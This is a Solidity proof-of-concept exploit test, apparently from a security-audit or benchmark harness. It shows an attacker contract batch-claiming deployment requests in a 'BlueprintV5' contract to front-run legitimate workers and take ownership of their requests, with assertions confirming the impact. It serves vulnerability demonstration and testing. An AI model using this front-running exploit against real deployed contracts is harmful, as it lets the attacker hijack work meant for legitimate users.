// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract BatchAttacker_397_L04_r1 {
    BlueprintV5 public bp;

    constructor(BlueprintV5 _bp) {
        bp = _bp;
    }

    function claim(bytes32[] calldata pids, bytes32[] calldata rids) external {
        for (uint256 i; i < rids.length; i++) {
            bp.submitDeploymentRequest(pids[i], rids[i]);
        }
    }
}

contract Exploit_397_L04_r1 is ExhibitHarness {
    function _mkReq(bytes32 pid, string memory prop) private returns (bytes32 rid) {
        vm.prank(address(0xAAAA));
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, prop, "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 p1 = bytes32(uint256(0x101));
        bytes32 p2 = bytes32(uint256(0x102));
        bytes32 p3 = bytes32(uint256(0x103));
        bytes32 r1 = _mkReq(p1, "proposal-one");
        bytes32 r2 = _mkReq(p2, "proposal-two");
        bytes32 r3 = _mkReq(p3, "proposal-three");

        // Probe 1: a legitimate worker picks up request #1 successfully.
        vm.prank(address(0xB0B));
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (p1, r1))
        );
        assertTrue(okBefore, "legit pickup should succeed before attack");

        // Attacker bundles claims for requests #2 and #3 in one transaction.
        BatchAttacker_397_L04_r1 atk = new BatchAttacker_397_L04_r1(blueprint);
        _attacker(address(atk));
        bytes32[] memory pids = new bytes32[](2);
        bytes32[] memory rids = new bytes32[](2);
        pids[0] = p2;
        pids[1] = p3;
        rids[0] = r2;
        rids[1] = r3;
        atk.claim(pids, rids);

        // Probe 2: a fresh legitimate worker can no longer pick up request #2.
        vm.prank(address(0xCAFE));
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (p2, r2))
        );
        assertFalse(okAfter, "front-run should block fresh legit pickup");

        // Attacker also captured request #3 in the same batch.
        (Status st3, address worker3) = blueprint.requestDeploymentStatus(r3);
        assertEq(uint256(st3), uint256(BlueprintCore.Status.Pickup), "request3 should be picked up");
        assertEq(worker3, address(atk), "attacker should own request3");
    }
}
